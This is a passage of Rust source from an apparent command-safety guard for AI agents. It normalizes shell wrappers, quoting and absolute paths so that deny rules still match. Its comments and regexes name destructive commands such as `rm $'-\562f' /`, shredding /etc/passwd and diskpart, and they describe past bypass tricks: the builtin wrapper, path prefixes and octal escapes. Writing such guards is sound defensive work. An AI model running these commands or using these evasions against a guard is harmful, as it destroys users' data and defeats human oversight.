                | "-q"
                | "--quiet"
                | "-y"
                | "--yes"
                | "-n"
                | "--no"
                | "--locked"
                | "--silent"
                | "--debug"
                | "--trace"
                | "--deny-net"
                | "--deny-all"
                | "--no-deps"
                | "--fresh-env"
        )
}

/// `mise [GLOBAL FLAGS] exec [TOOL@VERSION]... [--] <command>...` (and the
/// `mise x` alias) runs its trailing argv as a command (issue #257).
///
/// Global flags may precede the subcommand (`mise -v exec -- cmd` — v0.9.1
/// review false negative: the subcommand was only recognized at argv index
/// 1). The wrapped command starts at the first bare word (no `@`, not
/// `-`-leading) or after an explicit `--`; a *later* `--` belongs to the
/// wrapped command's own argv (e.g. a git pathspec separator), so the scan
/// must never run past a bare word. An unknown `-`-leading option bails
/// rather than guessing whether the following word is its value or the
/// command; `-c/--command` (an inline shell string) also bails.
fn mise_exec_wrapper_command_index(command: &str, tokens: &[NormalizeToken]) -> Option<usize> {
    let mut index = 1usize;
    let subcommand = loop {
        let word = wrapper_word(command, tokens, index)?;
        if wrapper_terminal_option(&word) {
            return None;
        }
        if mise_option_takes_separate_value(&word) {
            wrapper_word(command, tokens, index + 1)?;
            index += 2;
            continue;
        }
        if mise_flag_consumes_nothing(&word) {
            index += 1;
            continue;
        }
        if word.starts_with('-') {
            return None;
        }
        break word;
    };
    if subcommand != "exec" && subcommand != "x" {
        return None;
    }
    index += 1;
    while let Some(word) = wrapper_word(command, tokens, index) {
        if word == "--" {
            return (index + 1 < tokens.len()).then_some(index + 1);
        }
        if wrapper_terminal_option(&word) {
            return None;
        }
        if mise_option_takes_separate_value(&word) {
            wrapper_word(command, tokens, index + 1)?;
            index += 2;
            continue;
        }
        if mise_flag_consumes_nothing(&word) {
            index += 1;
            continue;
        }
        if word.starts_with('-') {
            // Unknown option (including `-c/--command`, whose payload is an
            // inline shell string): arity/semantics unmodeled — bail rather
            // than guess.
            return None;
        }
        if word.contains('@') {
            // TOOL@VERSION spec.
            index += 1;
            continue;
        }
        // First bare word: the wrapped command starts here.
        return Some(index);
    }
    None
}

/// In run mode, the first tool name ends xcrun's option list. Later words
/// belong to that tool (`simctl shutdown`, for example). Lookup modes and
/// unknown options do not establish an executable here.
fn xcrun_wrapper_command_index(command: &str, tokens: &[NormalizeToken]) -> Option<usize> {
    let mut words = tokens
        .iter()
        .enumerate()
        .skip(1)
        .map_while(|(index, token)| {
            if token.kind != NormalizeTokenKind::Word {
                return None;
            }
            Some((index, decode_posix_literal_word(token.text(command)?)?))
        });
    while let Some((index, word)) = words.next() {
        match word.as_ref() {
            "-sdk" | "--sdk" | "-toolchain" | "--toolchain" => {
                words.next()?;
            }
            "-r" | "--run" | "-l" | "--log" | "-v" | "--verbose" | "-n" | "--no-cache" | "-k"
            | "--kill-cache" => {}
            _ => return (!word.starts_with('-')).then_some(index),
        }
    }
    None
}

/// The executable basenames [`strip_posix_execution_frontend`] models. When a
/// command starts with one of these but the stripper bails (dynamic option
/// value, unmodeled flag), the wrapped command still executes at runtime, so
/// deny-direction analyses must not downgrade its words to argv data (#260).
pub(crate) fn is_posix_execution_frontend_basename(basename: &str) -> bool {
    matches!(
        basename,
        "exec"
            | "builtin"
            | "noglob"
            | "nocorrect"
            | "-"
            | "nohup"
            | "time"
            | "nice"
            | "ionice"
            | "setsid"
            | "timeout"
            | "stdbuf"
            | "chrt"
            | "busybox"
            | "mise"
            | "xcrun"
    )
}

pub(crate) fn strip_posix_execution_frontend(command: &str) -> Option<(&str, &'static str)> {
    let trimmed = command.trim_start();
    let tokens = tokenize_for_normalization(trimmed);
    let executable = wrapper_word(trimmed, &tokens, 0)?;
    let basename = executable.rsplit(['/', '\\']).next().unwrap_or(&executable);
    let mut filesystem_context_changed = false;
    let command_index = match basename {
        "exec" => exec_wrapper_command_index(trimmed, &tokens, &mut filesystem_context_changed)?,
        // `builtin NAME …` runs the shell builtin NAME, and when NAME is
        // `command`, `exec` or `builtin` the words after it execute. Not
        // stripping it left `builtin command git reset --hard` an unknown
        // program, allowed in POSIX (bd-builtin-wrapper-bypass-pbxa). A NAME
        // that is no builtin makes the shell fail without running anything,
        // so reading it as the executable can only add denials.
        "builtin" => {
            let word = wrapper_word(trimmed, &tokens, 1)?;
            if word == "--" {
                2
            } else if word.starts_with('-') {
                return None;
            } else {
                1
            }
        }
        // zsh's precommand modifiers take no options: `noglob git reset
        // --hard`, `nocorrect …` and `- …` run the command after them.
        "noglob" | "nocorrect" | "-" => {
            wrapper_word(trimmed, &tokens, 1)?;
            1
        }
        "nohup" => {
            let word = wrapper_word(trimmed, &tokens, 1)?;
            if word == "--" {
                2
            } else if word.starts_with('-') {
                return None;
            } else {
                1
            }
        }
        "time" => time_wrapper_command_index(trimmed, &tokens)?,
        "nice" => nice_wrapper_command_index(trimmed, &tokens)?,
        "ionice" => ionice_wrapper_command_index(trimmed, &tokens)?,
        "setsid" => setsid_wrapper_command_index(trimmed, &tokens)?,
        "timeout" => timeout_wrapper_command_index(trimmed, &tokens)?,
        "stdbuf" => stdbuf_wrapper_command_index(trimmed, &tokens)?,
        "chrt" => chrt_wrapper_command_index(trimmed, &tokens)?,
        "busybox" => busybox_wrapper_command_index(trimmed, &tokens)?,
        "mise" => mise_exec_wrapper_command_index(trimmed, &tokens)?,
        "xcrun" => xcrun_wrapper_command_index(trimmed, &tokens)?,
        _ => return None,
    };
    let remaining = wrapper_command_suffix(trimmed, &tokens, command_index)?;
    (!remaining.is_empty() && !starts_with_shell_redirection(remaining)).then_some((
        remaining,
        match basename {
            "exec" => "exec",
            "builtin" => "builtin",
            "noglob" => "noglob",
            "nocorrect" => "nocorrect",
            "-" => "zsh-dash",
            "nohup" => "nohup",
            "time" => "time",
            "nice" => "nice",
            "ionice" => "ionice",
            "setsid" => "setsid",
            "timeout" => "timeout",
            "stdbuf" => "stdbuf",
            "chrt" => "chrt",
            "busybox" => "busybox",
            "mise" => "mise-exec",
            "xcrun" => "xcrun",
            _ => unreachable!("wrapper basename was matched above"),
        },
    ))
}

/// Strip a POSIX execution frontend only when every preceding option has
/// unambiguous operand arity. Informational modes, process-selection modes,
/// dynamic tokens, unknown options, and missing commands remain unchanged.
fn strip_execution_wrapper(command: &str) -> Option<(String, StrippedWrapper)> {
    let trimmed = command.trim_start();
    let (remaining, wrapper_type) = strip_posix_execution_frontend(trimmed)?;
    let stripped_text = trimmed[..trimmed.len() - remaining.len()]
        .trim_end()
        .to_string();
    Some((
        remaining.to_string(),
        StrippedWrapper {
            wrapper_type,
            stripped_text,
        },
    ))
}

pub(crate) fn starts_with_shell_redirection(s: &str) -> bool {
    let bytes = s.trim_start().as_bytes();
    if bytes.is_empty() {
        return false;
    }

    if matches!(bytes[0], b'>' | b'<') || bytes.starts_with(b"&>") {
        return true;
    }

    let mut idx = 0;
    while idx < bytes.len() && bytes[idx].is_ascii_digit() {
        idx += 1;
    }

    idx > 0 && idx < bytes.len() && matches!(bytes[idx], b'>' | b'<')
}

#[must_use]
pub fn consume_word_token(bytes: &[u8], i: usize, len: usize) -> usize {
    consume_word_token_inner(bytes, i, len, false)
}

/// Consume one POSIX argv word, excluding adjacent local redirections.
/// Normalization deliberately keeps redirections in its token view; program
/// extraction needs the argv boundary, but must use the same quote walker.
pub(crate) fn consume_posix_word_token(bytes: &[u8], i: usize, len: usize) -> usize {
    consume_word_token_inner(bytes, i, len, true)
}

fn consume_word_token_inner(
    bytes: &[u8],
    mut i: usize,
    len: usize,
    stop_at_redirect: bool,
) -> usize {
    while i < len {
        let b = bytes[i];

        if b.is_ascii_whitespace() {
            break;
        }

        if b == b'$' && i + 1 < len && bytes[i + 1] == b'(' {
            i = consume_shell_paren_construct(bytes, i + 2, len);
            continue;
        }

        if matches!(b, b'<' | b'>') && i + 1 < len && bytes[i + 1] == b'(' {
            i = consume_shell_paren_construct(bytes, i + 2, len);
            continue;
        }

        if stop_at_redirect && matches!(b, b'<' | b'>') {
            break;
        }

        if b == b'&' && i + 1 < len && bytes[i + 1] == b'>' {
            if stop_at_redirect {
                break;
            }
            i += 2;
            if i < len && bytes[i] == b'>' {
                i += 1;
            }
            continue;
        }

        if matches!(b, b'|' | b';' | b'&' | b'(' | b')') {
            break;
        }

        match b {
            b'$' if i + 1 < len && bytes[i + 1] == b'\'' => {
                // ANSI-C quotes are one segment of the same word. An escaped
                // apostrophe does not end that segment (issue #570).
                i += 2;
                while i < len && bytes[i] != b'\'' {
                    i = if bytes[i] == b'\\' {
                        (i + 2).min(len)
                    } else {
                        i + 1
                    };
                }
                i = (i + 1).min(len);
            }
            b'`' => {
                // Preserve a complete substitution for the fallible decoder;
                // never pretend the prefix before its whitespace is static.
                i += 1;
                while i < len && bytes[i] != b'`' {
                    i = if bytes[i] == b'\\' {
                        (i + 2).min(len)
                    } else {
                        i + 1
                    };
                }
                i = (i + 1).min(len);
            }
            b'\\' => {
                // Handle CRLF escape (consumes 3 bytes: \, \r, \n)
                if i + 2 < len && bytes[i + 1] == b'\r' && bytes[i + 2] == b'\n' {
                    i += 3;
                } else {
                    // Skip escaped byte. This is conservative for UTF-8.
                    i = (i + 2).min(len);
                }
            }
            b'\'' => {
                // Single-quoted segment
                i += 1;
                while i < len && bytes[i] != b'\'' {
                    i += 1;
                }
                if i < len {
                    i += 1;
                }
            }
            b'"' => {
                // Double-quoted segment
                i += 1;
                while i < len {
                    match bytes[i] {
                        b'"' => {
                            i += 1;
                            break;
                        }
                        b'\\' => {
                            i = (i + 2).min(len);
                        }
                        b'$' if i + 1 < len && bytes[i + 1] == b'(' => {
                            i = consume_shell_paren_construct(bytes, i + 2, len);
                        }
                        _ => {
                            i += 1;
                        }
                    }
                }
            }
            _ => {
                i += 1;
            }
        }
    }

    i
}

pub(crate) fn consume_shell_paren_construct(bytes: &[u8], mut i: usize, len: usize) -> usize {
    let mut depth = 1usize;

    while i < len {
        match bytes[i] {
            b'(' => {
                depth += 1;
                i += 1;
            }
            b')' => {
                depth = depth.saturating_sub(1);
                i += 1;
                if depth == 0 {
                    return i;
                }
            }
            b'\\' => {
                i = (i + 2).min(len);
            }
            b'\'' => {
                i += 1;
                while i < len && bytes[i] != b'\'' {
                    i += 1;
                }
                if i < len {
                    i += 1;
                }
            }
            b'"' => {
                i += 1;
                while i < len {
                    match bytes[i] {
                        b'"' => {
                            i += 1;
                            break;
                        }
                        b'\\' => {
                            i = (i + 2).min(len);
                        }
                        b'$' if i + 1 < len && bytes[i + 1] == b'(' => {
                            i = consume_shell_paren_construct(bytes, i + 2, len);
                        }
                        _ => {
                            i += 1;
                        }
                    }
                }
            }
            _ => {
                i += 1;
            }
        }
    }

    len
}

/// Regex to strip absolute paths from git/rm/find/unlink/truncate binaries.
///
/// Handles both Unix paths (`/path/to/bin/git`) and Windows paths (`C:/path/to/git.exe`).
/// For Windows, matches drive letters (C:) followed by either forward or back slashes.
///
/// `find`, `unlink`, `truncate`, and `shred` are included so the
/// corresponding destructive patterns catch path-prefixed invocations
/// (`/usr/bin/find / -delete`, `/usr/bin/unlink /etc/passwd`,
/// `/usr/bin/truncate -s 0 /etc/passwd`, `/usr/bin/shred -fzu
/// /etc/passwd`). Without this, an agent could bypass the rules by
/// writing the absolute path.
pub static PATH_NORMALIZER: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"^(?:",
        // Unix paths ending in bin/
        r"/(?:\S*/)*s?bin/",
        r"|",
        // Windows paths: drive letter followed by path
        // Handles both C:/ and C:\ style paths
        // Uses [^\s]* to match path segments (note: won't handle spaces in paths)
        r"[A-Za-z]:[/\\](?:[^\s/\\]*[/\\])*",
        r")",
        // Capture the binary name. Unix verbs stay case-SENSITIVE; the Windows
        // destructive system exes are matched case-INSENSITIVELY (Windows paths
        // and executable names are case-insensitive), so e.g.
        // `C:\Windows\System32\DiskPart.EXE` normalizes to `DiskPart`, which the
        // windows.* pack patterns then match via their own inline `(?i)` flag.
        // Only path-qualifiable real exes are listed here; cmd builtins
        // (del/rd/rmdir/erase) and PowerShell cmdlets are never path-prefixed.
        r"(rm|git|find|unlink|truncate|shred|tar|dd|mv|(?i:format|diskpart|vssadmin|reg|net|robocopy|cipher|takeown|icacls|fsutil|bcdedit|wmic|schtasks|sc|wsl))",
        // Optional .exe/.com extension (case-insensitive for Windows)
        r"(?i:\.exe|\.com)?",
        // Must be followed by whitespace or end
        r"(?=\s|$)"
    ))
    .unwrap()
});

/// Regex for normalizing quoted paths that may contain spaces.
///
/// Handles commands like:
/// - `"C:/Program Files/Git/bin/git.exe" status` → `git status`
/// - `"/usr/local/bin/git" status` → `git status`
///
/// This regex matches:
/// - Opening double quote
/// - A path (Unix or Windows, may contain spaces)
/// - The binary name (git, rm)
/// - Optional .exe extension
/// - Closing double quote
pub static QUOTED_PATH_NORMALIZER: LazyLock<Regex> = LazyLock::new(|| {
    // Matches quoted paths like "C:/Program Files/Git/bin/git.exe" or "/usr/bin/git"
    // Note: Uses [^"]+ to match path content (may include spaces)
    Regex::new(
        r#"^"(?:[^"]+/|[A-Za-z]:[^"]+[/\\])(rm|git|find|unlink|truncate|shred|tar|dd|mv|(?i:format|diskpart|vssadmin|reg|net|robocopy|cipher|takeown|icacls|fsutil|bcdedit|wmic|schtasks|sc|wsl))(?i:\.exe|\.com)?""#,
    )
    .unwrap()
});

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum NormalizeTokenKind {
    Word,
    Separator,
}

#[derive(Debug, Clone)]
pub struct NormalizeToken {
    pub kind: NormalizeTokenKind,
    pub byte_range: Range<usize>,
}

impl NormalizeToken {
    #[inline]
    #[must_use]
    pub fn text<'a>(&self, command: &'a str) -> Option<&'a str> {
        command.get(self.byte_range.clone())
    }
}

pub type NormalizeTokens = SmallVec<[NormalizeToken; 16]>;

/// The shell syntax that produced a raw command token.
///
/// This is intentionally explicit rather than auto-detected: the caller owns
/// the trustworthy execution context (hook, shell adapter, or test harness),
/// while a command string alone is inherently ambiguous.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ShellDialect {
    Posix,
    PowerShell,
    Cmd,
    Unknown,
}

/// Whether a raw token is shell syntax or opaque user data.
///
/// Only syntax tokens may be decoded. In particular, option values that happen
/// to contain backticks or carets must be passed as [`Self::Data`] so their
/// bytes remain exactly as supplied by the user.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum ShellTokenRole {
    Syntax,
    Data,
}

/// Stateful, token-level shell syntax decoder.
///
/// The state is needed only for PowerShell's `--%` stop-parsing token. Create a
/// decoder per command segment. A syntax token whose decoded value is `--%`
/// (including quoted forms) is consumed as shell control syntax
/// ([`Self::decode`] returns `None`); subsequent tokens are still returned as
/// parser-visible tokens, but byte-for-byte because PowerShell no longer
/// interprets their shell syntax. POSIX syntax-role tokens decode only
/// deterministic quote/escape syntax; unknown and data-role input deliberately
/// remain unchanged.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) struct ShellTokenDecoder {
    dialect: ShellDialect,
    powershell_stop_parsing: bool,
}

impl ShellTokenDecoder {
    #[must_use]
    pub(crate) const fn new(dialect: ShellDialect) -> Self {
        Self {
            dialect,
            powershell_stop_parsing: false,
        }
    }

    /// Decode one raw token according to its parser role.
    ///
    /// PowerShell backticks escape the following character outside
    /// single-quoted verbatim strings, including inside double quotes. A
    /// backtick immediately before LF or CRLF is a line continuation and both
    /// are removed. Cmd carets remove exactly one escape layer outside double
    /// quotes; carets inside double quotes are literal. POSIX decoding handles
    /// ordinary quote/backslash concatenation plus Bash ANSI-C and locale
    /// quoting, while preserving unresolved expansions. Data tokens are never
    /// decoded by any dialect.
    ///
    /// `None` means that the token is shell-only control syntax and must not be
    /// passed to the downstream argv parser. Currently this is returned only
    /// for a PowerShell syntax token whose decoded value is `--%`. Callers must
    /// continue parsing later tokens: after `--%`, an exact `--delete` remains
    /// visible to Git, while an escaped-looking ``--d`elete`` remains literal.
    #[must_use]
    pub(crate) fn decode<'a>(
        &mut self,
        token: &'a str,
        role: ShellTokenRole,
    ) -> Option<Cow<'a, str>> {
        if role == ShellTokenRole::Data {
            return Some(Cow::Borrowed(token));
        }

        match self.dialect {
            ShellDialect::Posix => Some(decode_posix_syntax_token(token)),
            ShellDialect::Unknown => Some(Cow::Borrowed(token)),
            ShellDialect::PowerShell => {
                if self.powershell_stop_parsing {
                    return Some(Cow::Borrowed(token));
                }
                let decoded = decode_powershell_syntax_token(token);
                if decoded.as_ref() == "--%" {
                    self.powershell_stop_parsing = true;
                    return None;
                }
                Some(decoded)
            }
            ShellDialect::Cmd => Some(decode_cmd_syntax_token(token)),
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum PosixQuote {
    Unquoted,
    Single,
    Double,
}

pub(crate) fn decode_posix_syntax_token(token: &str) -> Cow<'_, str> {
    decode_posix_token(token, false).unwrap_or(Cow::Borrowed(token))
}

/// The value of a literal POSIX argv word. Unlike the syntax matching view,
/// failure is explicit: expansions, translation, and malformed quoting must
/// not be mistaken for a completely recovered inline program (issue #570).
pub(crate) fn decode_posix_literal_word(token: &str) -> Option<Cow<'_, str>> {
    decode_posix_token(token, true)
}

fn decode_posix_token(token: &str, literal_word: bool) -> Option<Cow<'_, str>> {
    if !token
        .as_bytes()
        .iter()
        .any(|byte| matches!(*byte, b'\'' | b'"' | b'\\' | b'$' | b'`' | b'<' | b'>'))
    {
        return (!literal_word || !token.contains(['*', '?', '[', '{', '~']))
            .then_some(Cow::Borrowed(token));
    }

    let mut output = String::with_capacity(token.len());
    let mut chars = token.chars().peekable();
    let mut quote = PosixQuote::Unquoted;
    let mut changed = false;

    while let Some(ch) = chars.next() {
        match quote {
            PosixQuote::Single => {
                if ch == '\'' {
                    quote = PosixQuote::Unquoted;
                    changed = true;
                } else {
                    output.push(ch);
                }
            }
            PosixQuote::Double => match ch {
                '"' => {
                    quote = PosixQuote::Unquoted;
                    changed = true;
                }
                '\\' => {
                    let escaped = chars.next()?;
                    match escaped {
                        '\n' => changed = true,
                        '\r' if chars.peek() == Some(&'\n') => {
                            chars.next();
                            changed = true;
                        }
                        '$' | '`' | '"' | '\\' => {
                            output.push(escaped);
                            changed = true;
                        }
                        other => {
                            // POSIX retains a backslash before characters that
                            // are not special inside double quotes.
                            output.push('\\');
                            output.push(other);
                        }
                    }
                }
                '$' if literal_word && !posix_dollar_expands(chars.peek().copied()) => {
                    output.push('$');
                }
                '$' | '`' => return None,
                other => output.push(other),
            },
            PosixQuote::Unquoted => match ch {
                '\'' => {
                    quote = PosixQuote::Single;
                    changed = true;
                }
                '"' => {
                    quote = PosixQuote::Double;
                    changed = true;
                }
                '\\' => {
                    let escaped = chars.next()?;
                    changed = true;
                    match escaped {
                        '\n' => {}
                        '\r' if chars.peek() == Some(&'\n') => {
                            chars.next();
                        }
                        other => output.push(other),
                    }
                }
                '$' if chars.peek() == Some(&'\'') => {
                    chars.next();
                    if decode_ansi_c_quoted(&mut chars, &mut output).is_err() {
                        return None;
                    }
                    changed = true;
                }
                '$' if chars.peek() == Some(&'"') => {
                    if literal_word {
                        return None; // The locale may replace the program.
                    }
                    // Bash locale-translation quoting has double-quote shell
                    // semantics after translation. Literal option spellings
                    // are deterministic; nested expansions still fail open.
                    chars.next();
                    quote = PosixQuote::Double;
                    changed = true;
                }
                '$' if literal_word && !posix_dollar_expands(chars.peek().copied()) => {
                    output.push('$');
                }
                '$' | '`' => return None,
                '<' | '>' if literal_word || chars.peek() == Some(&'(') => return None,
                '*' | '?' | '[' | '{' | '~' if literal_word => return None,
                other => output.push(other),
            },
        }
    }

    if quote != PosixQuote::Unquoted {
        return None;
    }

    if changed {
        Some(Cow::Owned(output))
    } else {
        Some(Cow::Borrowed(token))
    }
}

pub(crate) fn posix_dollar_expands(next: Option<char>) -> bool {
    next.is_some_and(|ch| {
        ch.is_ascii_alphanumeric()
            || matches!(
                ch,
                '_' | '(' | '{' | '[' | '$' | '?' | '!' | '#' | '@' | '*' | '-'
            )
    })
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) struct InvalidAnsiCQuote;

/// Decode the body of a Bash `$'…'` string, the opening `$'` already
/// consumed, through its closing quote.
pub(crate) fn decode_ansi_c_quoted(
    chars: &mut std::iter::Peekable<std::str::Chars<'_>>,
    output: &mut String,
) -> Result<(), InvalidAnsiCQuote> {
    while let Some(ch) = chars.next() {
        if ch == '\'' {
            return Ok(());
        }
        if ch != '\\' {
            output.push(ch);
            continue;
        }

        let escaped = chars.next().ok_or(InvalidAnsiCQuote)?;
        match escaped {
            '\n' => {}
            '\r' if chars.peek() == Some(&'\n') => {
                chars.next();
            }
            'a' => output.push('\u{0007}'),
            'b' => output.push('\u{0008}'),
            'e' | 'E' => output.push('\u{001b}'),
            'f' => output.push('\u{000c}'),
            'n' => output.push('\n'),
            'r' => output.push('\r'),
            't' => output.push('\t'),
            'v' => output.push('\u{000b}'),
            '\\' | '\'' | '"' | '?' => output.push(escaped),
            'c' => {
                let control = chars.next().ok_or(InvalidAnsiCQuote)?;
                if !control.is_ascii() {
                    return Err(InvalidAnsiCQuote);
                }
                let byte = control as u8;
                let value = if byte == b'?' {
                    0x7f
                } else {
                    byte.to_ascii_uppercase() & 0x1f
                };
                if value == 0 {
                    return discard_ansi_c_quote_tail(chars);
                }
                output.push(char::from(value));
            }
            'x' => {
                let value = consume_radix_digits(chars, 16, 2).ok_or(InvalidAnsiCQuote)?;
                if value == 0 {
                    return discard_ansi_c_quote_tail(chars);
                }
                if value > u32::from(u8::MAX) {
                    return Err(InvalidAnsiCQuote);
                }
                output.push(char::from_u32(value).ok_or(InvalidAnsiCQuote)?);
            }
            'u' => {
                let value = consume_radix_digits(chars, 16, 4).ok_or(InvalidAnsiCQuote)?;
                if value == 0 {
                    return discard_ansi_c_quote_tail(chars);
                }
                output.push(char::from_u32(value).ok_or(InvalidAnsiCQuote)?);
            }
            'U' => {
                let value = consume_radix_digits(chars, 16, 8).ok_or(InvalidAnsiCQuote)?;
                if value == 0 {
                    return discard_ansi_c_quote_tail(chars);
                }
                output.push(char::from_u32(value).ok_or(InvalidAnsiCQuote)?);
            }
            first @ '0'..='7' => {
                let mut value = first.to_digit(8).ok_or(InvalidAnsiCQuote)?;
                for _ in 0..2 {
                    let Some(next) = chars.peek().copied() else {
                        break;
                    };
                    let Some(digit) = next.to_digit(8) else {
                        break;
                    };
                    chars.next();
                    value = value
                        .checked_mul(8)
                        .and_then(|n| n.checked_add(digit))
                        .ok_or(InvalidAnsiCQuote)?;
                }
                // bash and zsh keep the low byte of an overlong octal
                // escape: `$'\562'` is `r` (0o562 & 0xff), not an error. An
                // error here left `rm $'-\562f' /` undecoded, i.e. unread.
                let value = value & 0xff;
                if value == 0 {
                    return discard_ansi_c_quote_tail(chars);
                }
                output.push(char::from_u32(value).ok_or(InvalidAnsiCQuote)?);
            }
            other => {
                // Bash preserves the backslash for unknown ANSI-C escapes.
                output.push('\\');
                output.push(other);
            }
        }
    }

    Err(InvalidAnsiCQuote)
}

/// Bash strings cannot contain NUL. Within `$'...'`, the first decoded NUL
/// truncates that quoted segment's value, while parsing still continues to its
/// closing quote and any later concatenated shell text remains significant.
fn discard_ansi_c_quote_tail(
    chars: &mut std::iter::Peekable<std::str::Chars<'_>>,
) -> Result<(), InvalidAnsiCQuote> {
    while let Some(ch) = chars.next() {
        match ch {
            '\\' => {
                chars.next().ok_or(InvalidAnsiCQuote)?;
            }
            '\'' => return Ok(()),
            _ => {}
        }
    }
    Err(InvalidAnsiCQuote)
}

fn consume_radix_digits(
    chars: &mut std::iter::Peekable<std::str::Chars<'_>>,
    radix: u32,
    max_digits: usize,
) -> Option<u32> {
    let mut value = 0u32;
    let mut consumed = 0usize;
    while consumed < max_digits {
        let digit = chars.peek().and_then(|ch| ch.to_digit(radix));
        let Some(digit) = digit else {
            break;
        };
        chars.next();
        value = value.checked_mul(radix)?.checked_add(digit)?;
        consumed += 1;
    }
    (consumed > 0).then_some(value)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum PowerShellQuote {
    Unquoted,
    Single,
    Double,
}

fn decode_powershell_syntax_token(token: &str) -> Cow<'_, str> {
    if !token
        .as_bytes()
        .iter()
        .any(|byte| matches!(*byte, b'\'' | b'"' | b'`'))
    {
        return Cow::Borrowed(token);
    }

    let mut output = String::with_capacity(token.len());
    let mut chars = token.chars().peekable();
    let mut quote = PowerShellQuote::Unquoted;
    let mut changed = false;

    while let Some(ch) = chars.next() {
        match quote {
            PowerShellQuote::Single => {
                if ch == '\'' {
                    if chars.peek() == Some(&'\'') {
                        // PowerShell represents a literal apostrophe inside a
                        // single-quoted string by doubling it.
                        chars.next();
                        output.push('\'');
                    } else {
                        quote = PowerShellQuote::Unquoted;
                    }
                    changed = true;
                } else {
                    // Backticks are ordinary bytes in verbatim single quotes.
                    output.push(ch);
                }
            }
            PowerShellQuote::Unquoted | PowerShellQuote::Double => match ch {
                '\'' if quote == PowerShellQuote::Unquoted => {
                    quote = PowerShellQuote::Single;
                    changed = true;
                }
                '"' => {
                    quote = if quote == PowerShellQuote::Double {
                        PowerShellQuote::Unquoted
                    } else {
                        PowerShellQuote::Double
                    };
                    changed = true;
                }
                '`' => {
                    let Some(escaped) = chars.next() else {
                        // A trailing backtick is incomplete syntax. Preserve
                        // the entire raw token and fail open.
                        return Cow::Borrowed(token);
                    };
                    changed = true;
                    match escaped {
                        '\n' => {}
                        '\r' if chars.peek() == Some(&'\n') => {
                            chars.next();
                        }
                        other => output.push(other),
                    }
                }
                other => output.push(other),
            },
        }
    }

    if quote != PowerShellQuote::Unquoted {
        // Do not reinterpret malformed/incomplete quoting.
        return Cow::Borrowed(token);
    }

    if changed {
        Cow::Owned(output)
    } else {
        Cow::Borrowed(token)
    }
}

fn decode_cmd_syntax_token(token: &str) -> Cow<'_, str> {
    if !token
        .as_bytes()
        .iter()
        .any(|byte| matches!(*byte, b'"' | b'^'))
    {
        return Cow::Borrowed(token);
    }

    let mut output = String::with_capacity(token.len());
    let mut chars = token.chars().peekable();
    let mut in_double_quotes = false;
    let mut changed = false;

    while let Some(ch) = chars.next() {
        match ch {
            '"' => {
                in_double_quotes = !in_double_quotes;
                changed = true;
            }
            '^' if !in_double_quotes => {
                let Some(escaped) = chars.next() else {
                    // A trailing caret is incomplete syntax. Preserve the
                    // entire raw token and fail open.
                    return Cow::Borrowed(token);
                };
                changed = true;
                match escaped {
                    '\n' => {}
                    '\r' if chars.peek() == Some(&'\n') => {
                        chars.next();
                    }
                    other => output.push(other),
                }
            }
            other => output.push(other),
        }
    }

    if in_double_quotes {
        // Do not reinterpret malformed/incomplete quoting.
        return Cow::Borrowed(token);
    }

    if changed {
        Cow::Owned(output)
    } else {
        Cow::Borrowed(token)
    }
}

/// Decode the non-structural caret escapes that `cmd.exe` removes before it
/// passes a word to the invoked program.
///
/// Unlike [`decode_cmd_syntax_token`], this view deliberately retains quotes
/// and caret-escaped shell metacharacters. Removing the caret from `^&`, `^|`,
/// `^<`, `^>`, `^(`, or `^)` would turn literal argument data into an apparent
/// command boundary or redirection when the normalized string is tokenized
/// again. Ordinary argv bytes are safe to reveal: `-^T`, `st^op`, and
/// `dr^op.example.com` reach the invoked program as `-T`, `stop`, and
/// `drop.example.com`, respectively. Carets inside double quotes are literal
/// in Cmd and remain untouched.
fn decode_cmd_pattern_piece(piece: &str) -> Cow<'_, str> {
    if !piece.contains('^') {
        return Cow::Borrowed(piece);
    }

    let mut output = String::with_capacity(piece.len());
    let mut chars = piece.chars().peekable();
    let mut in_double_quotes = false;
    let mut changed = false;

    while let Some(ch) = chars.next() {
        match ch {
            '"' => {
                in_double_quotes = !in_double_quotes;
                output.push(ch);
            }
            '^' if !in_double_quotes => {
                let Some(escaped) = chars.next() else {
                    // A trailing caret is incomplete syntax. Preserve the
                    // entire piece rather than guessing at Cmd's recovery.
                    return Cow::Borrowed(piece);
                };
                match escaped {
                    '\n' => changed = true,
                    '\r' if chars.peek() == Some(&'\n') => {
                        chars.next();
                        changed = true;
                    }
                    // A caret-escaped quote reaches the native command line as
                    // argv grouping, but it never opens a Cmd quote. Drop it
                    // from the matching view instead of synthesizing a bare
                    // quote: a later tokenizer must not let `^"safe& curl^"`
                    // swallow the real `&` separator. This still makes
                    // `curl ^"-T^"` equivalent to `curl -T`.
                    '"' => {
                        changed = true;
                    }
                    // Retain escape provenance for bytes whose bare form would
                    // change the command structure on a later tokenizer pass.
                    '^' | '&' | '|' | '<' | '>' | '(' | ')' => {
                        output.push('^');
                        output.push(escaped);
                    }
                    other if other.is_whitespace() => {
                        output.push('^');
                        output.push(other);
                    }
                    other => {
                        output.push(other);
                        changed = true;
                    }
                }
            }
            other => output.push(other),
        }
    }

    if in_double_quotes {
        // Do not reinterpret malformed/incomplete quoting.
        return Cow::Borrowed(piece);
    }

    if changed {
        Cow::Owned(output)
    } else {
        Cow::Borrowed(piece)
    }
}

/// Build the Cmd matching view from raw-token boundaries.
///
/// Tokenizing first is essential for one-layer semantics. For example, the
/// first two carets in `^^&` produce a literal caret while the following `&`
/// remains a real command separator. Retaining `^^` in the word and the raw
/// separator as distinct pieces prevents a later tokenizer from treating the
/// synthesized caret as an escape for that separator.
fn decode_cmd_pattern_view(command: &str) -> Cow<'_, str> {
    if !command.contains('^') {
        return Cow::Borrowed(command);
    }

    let tokens = tokenize_cmd_raw(command);
    let mut output = String::with_capacity(command.len());
    let mut last = 0usize;
    let mut changed = false;
    let mut segment_has_command = false;
    let mut command_is_assignment = false;

    for token in &tokens {
        let Some(gap) = command.get(last..token.byte_range.start) else {
            return Cow::Borrowed(command);
        };
        let decoded_gap = decode_cmd_pattern_piece(gap);
        changed |= decoded_gap.as_ref() != gap;
        output.push_str(decoded_gap.as_ref());

        let Some(raw) = token.text(command) else {
